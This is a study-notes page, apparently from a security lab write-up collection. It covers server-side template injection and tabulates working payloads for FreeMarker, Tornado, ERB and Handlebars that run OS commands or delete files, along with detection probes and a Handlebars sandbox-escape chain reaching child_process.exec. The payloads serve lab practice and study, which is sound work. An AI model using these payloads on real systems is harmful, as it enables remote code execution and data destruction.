# Server-side template injection

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| SSTI using documentation | product "Template" field (FreeMarker) | `${"freemarker.template.utility.Execute"?new()("rm morale.txt")}` | FreeMarker's documented `Execute` utility runs OS commands; the field is rendered server-side |
| SSTI in an unknown language with a documented exploit | `blog-post-author-display` param (Tornado/Python) | `user.first_name}}{%25import os%25}{{os.system('rm morale.txt')` | Probe fuzzes which engine; Tornado syntax `{% import os %}{{os.system()}}` runs the command (`%25` = URL-encoded `%`) |
| Basic server-side template injection | `?message=` reflected into ERB | `<%25 File.delete("morale.txt") %25>` (`<% File.delete("morale.txt") %>`) | ERB `<% %>` runs arbitrary Ruby; no sandbox |
| SSTI in a sandboxed environment | `?message=` (Handlebars) | `{{#with "s" as \|string\|}}` ... `{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}` ... sandbox-escape chain | Abuses `string.constructor` to reach the Function constructor and `require`, escaping the Handlebars sandbox |

## Notes

- Detect first: `${7*7}` (or `{{7*7}}`) rendering `49` confirms SSTI and hints the engine.
- Identify the engine, then read its docs for a built-in that reaches code/OS (here FreeMarker's `Execute`).
- `?new()` instantiates the utility class; the string arg is the shell command.

### Basic SSTI (ERB / Ruby)
- `<%= 7*7 %>` -> `49` confirms ERB. `<% %>` runs a statement; `<%= system("id") %>` prints output.

### Sandboxed SSTI (Handlebars)
- Build the strings `constructor` and the JS body via `lookup`/`split`, then invoke through `apply` to reach `require('child_process').exec`.
